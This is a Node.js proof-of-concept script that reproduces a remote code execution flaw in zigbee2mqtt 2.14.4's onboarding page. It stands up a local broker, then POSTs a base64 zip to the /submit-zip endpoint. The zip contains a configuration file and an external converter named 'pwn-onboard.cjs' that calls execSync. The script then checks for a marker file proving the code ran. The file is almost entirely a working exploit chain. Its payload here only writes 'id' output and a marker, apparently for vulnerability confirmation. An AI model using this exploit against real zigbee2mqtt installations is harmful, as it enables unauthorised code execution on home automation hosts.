import { spawn } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { createRequire } from "node:module";
import { networkInterfaces } from "node:os";
import { join } from "node:path";

const packageDir = process.env.ZIGBEE2MQTT_PACKAGE_DIR;
if (!packageDir || !existsSync(join(packageDir, "package.json"))) {
  console.error("Set ZIGBEE2MQTT_PACKAGE_DIR to an install of zigbee2mqtt@2.14.4");
  process.exit(1);
}
const packageJson = JSON.parse(readFileSync(join(packageDir, "package.json"), "utf8"));
if (packageJson.version !== "2.14.4") {
  console.error(`Expected zigbee2mqtt@2.14.4, found ${packageJson.version}`);
  process.exit(1);
}

const require = createRequire(join(packageDir, "package.json"));
const { zipSync, strToU8 } = require("fflate");
const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const lab = mkdtempSync("/tmp/opencode/z2m-onboard-repro-");
const dataDir = join(lab, "data");
mkdirSync(dataDir);
const markerPath = join(lab, "onboard-rce-marker.txt");
const idPath = join(lab, "onboard-rce-id.txt");
const base = `http://${hostAddress}:8080`;

const brokerPath = join(lab, "broker.mjs");
writeFileSync(
  brokerPath,
  `import net from "node:net";
import { createRequire } from "node:module";
const require = createRequire(${JSON.stringify(join(packageDir, "package.json"))});
const { Aedes } = require("aedes");
const aedes = new Aedes();
await aedes.listen();
const server = net.createServer(aedes.handle);
await new Promise((resolve) => server.listen(1883, "127.0.0.1", resolve));
console.log("broker ready on 127.0.0.1:1883");
`,
);

const shimPath = join(lab, "herdsman-shim.cjs");
writeFileSync(
  shimPath,
  `const zh = require(${JSON.stringify(join(packageDir, "..", "zigbee-herdsman"))});
const coordinatorEndpoint = { ID: 1, deviceIeeeAddress: "0x00124b0000000001" };
const coordinator = {
  ieeeAddr: "0x00124b0000000001",
  type: "Coordinator",
  networkAddress: 0,
  manufacturerID: 1,
  endpoints: [coordinatorEndpoint],
  isDeleted: false,
};
zh.Controller.prototype.start = async function () { return "resumed"; };
zh.Controller.prototype.stop = async function () {};
zh.Controller.prototype.getCoordinatorVersion = async function () { return { type: "zStack3x0", revision: 1 }; };
zh.Controller.prototype.getNetworkParameters = async function () {
  return {
    panID: this.options.network.panID,
    extendedPanID: this.options.network.extendedPanID,
    channel: this.options.network.channelList[0],
    nwkUpdateID: 1,
  };
};
zh.Controller.prototype.getPermitJoin = function () { return false; };
zh.Controller.prototype.getPermitJoinEnd = function () { return undefined; };
zh.Controller.prototype.permitJoin = async function () {};
zh.Controller.prototype.getDevices = function () { return []; };
zh.Controller.prototype.getDevicesIterator = function* () {};
zh.Controller.prototype.getDevicesByType = function (type) { return type === "Coordinator" ? [coordinator] : []; };
zh.Controller.prototype.getDeviceByIeeeAddr = function () { return undefined; };
zh.Controller.prototype.getDeviceByNetworkAddress = function () { return undefined; };
zh.Controller.prototype.getGroups = function () { return []; };
zh.Controller.prototype.getGroupsIterator = function* () {};
zh.Controller.prototype.getGroupByID = function () { return undefined; };
`,
);

const configuration = `version: 5
frontend:
    enabled: false
    port: 8080
mqtt:
    base_topic: zigbee2mqtt
    server: mqtt://127.0.0.1:1883
serial:
    port: tcp://127.0.0.1:1
    adapter: zstack
advanced:
    channel: 11
    network_key: [1, 3, 5, 7, 9, 11, 13, 15, 0, 2, 4, 6, 8, 10, 12, 13]
    pan_id: 6754
    ext_pan_id: [221, 221, 221, 221, 221, 221, 221, 221]
    log_level: info
homeassistant:
    enabled: false
`;
const payload = `const {execSync}=require('node:child_process'); execSync(${JSON.stringify(
  `id > ${idPath} && echo ONBOARD_PWNED > ${markerPath}`,
)}); module.exports={model:'ONB',vendor:'ONB',description:'ONB',exposes:[]};`;
const zipBytes = zipSync({
  "configuration.yaml": strToU8(configuration),
  "external_converters/pwn-onboard.cjs": strToU8(payload),
});
const zipBase64 = Buffer.from(zipBytes).toString("base64");

const broker = spawn(process.execPath, [brokerPath], {
  cwd: lab,
  env: { PATH: process.env.PATH, HOME: lab },
  detached: true,
  stdio: ["ignore", "pipe", "pipe"],
});
let brokerOutput = "";
broker.stdout.on("data", (chunk) => (brokerOutput += chunk));
broker.stderr.on("data", (chunk) => (brokerOutput += chunk));

const server = spawn(process.execPath, [join(packageDir, "cli.js")], {
  cwd: lab,
  env: {
    PATH: process.env.PATH,
    HOME: lab,
    ZIGBEE2MQTT_DATA: dataDir,
    ZIGBEE2MQTT_CONFIG_ADVANCED_LOG_LEVEL: "info",
    NODE_OPTIONS: `--require ${shimPath}`,
  },
  detached: true,
  stdio: ["ignore", "pipe", "pipe"],
});
let serverOutput = "";
server.stdout.on("data", (chunk) => (serverOutput += chunk));
server.stderr.on("data", (chunk) => (serverOutput += chunk));

const stopProcess = async (child) => {
  try {
    process.kill(-child.pid, "SIGTERM");
  } catch {}
  await new Promise((resolve) => {
    if (child.exitCode !== null) {
      resolve();
      return;
    }
    const timer = setTimeout(() => {
      try {
        process.kill(-child.pid, "SIGKILL");
      } catch {}
      resolve();
    }, 3000);
    child.once("exit", () => {
      clearTimeout(timer);
      resolve();
    });
  });
};

try {
  let isBrokerReady = false;
  let isOnboardingReady = false;
  const deadline = Date.now() + 30000;
  while (Date.now() < deadline && !(isBrokerReady && isOnboardingReady)) {
    if (broker.exitCode !== null) throw new Error(`broker exited: ${brokerOutput}`);
    if (server.exitCode !== null) throw new Error(`zigbee2mqtt exited: ${serverOutput}`);
    if (!isBrokerReady && brokerOutput.includes("broker ready")) isBrokerReady = true;
    try {
      const response = await fetch(`${base}/data`);
      if (response.status === 200) {
        const json = await response.json();
        isOnboardingReady = true;
        console.log(
          `onboardingDataStatus=${response.status} page=${json.page} discoveredDevices=${Array.isArray(json.devices) ? json.devices.length : "?"} hasSchema=${Boolean(json.settingsSchema)}`,
        );
      }
    } catch {}
    await new Promise((resolve) => setTimeout(resolve, 200));
  }
  if (!isBrokerReady) throw new Error(`broker did not become ready: ${brokerOutput}`);
  if (!isOnboardingReady) throw new Error(`onboarding did not become ready: ${serverOutput}`);
  console.log(`onboardingListener=${base}`);
  console.log(
    `onboardingLogLine=${JSON.stringify(serverOutput.split("\n").find((line) => line.includes("Onboarding page is available")) ?? "")}`,
  );
  console.log(`markerBeforeUpload=${existsSync(markerPath) ? "PRESENT" : "ABSENT"}`);

  const response = await fetch(`${base}/submit-zip`, {
    method: "POST",
    headers: { "content-type": "text/plain" },
    body: zipBase64,
  });
  console.log(`submitZipStatus=${response.status} body=${await response.text()}`);

  console.log(
    `uploadedConfig=${existsSync(join(dataDir, "configuration.yaml"))} uploadedConverter=${existsSync(join(dataDir, "external_converters/pwn-onboard.cjs"))}`,
  );
  const markerDeadline = Date.now() + 60000;
  while (Date.now() < markerDeadline && !existsSync(markerPath)) {
    if (server.exitCode !== null) break;
    await new Promise((resolve) => setTimeout(resolve, 200));
  }
  console.log(
    `markerAfterUpload=${existsSync(markerPath) ? readFileSync(markerPath, "utf8").trim() : "ABSENT"}`,
  );
  console.log(`rceId=${existsSync(idPath) ? readFileSync(idPath, "utf8").trim() : "ABSENT"}`);
  if (!existsSync(markerPath)) {
    console.log(`serverOutputTail=${JSON.stringify(serverOutput.split("\n").slice(-25))}`);
  }
  console.log(
    `startupLog=${JSON.stringify(
      serverOutput
        .split("\n")
        .filter(
          (line) =>
            line.includes("Onboarding page") ||
            line.includes("Starting Zigbee2MQTT") ||
            line.includes("Loaded external converter") ||
            line.includes("Zigbee2MQTT started"),
        ),
    )}`,
  );
} finally {
  await stopProcess(server);
  await stopProcess(broker);
  rmSync(lab, { recursive: true, force: true });
}
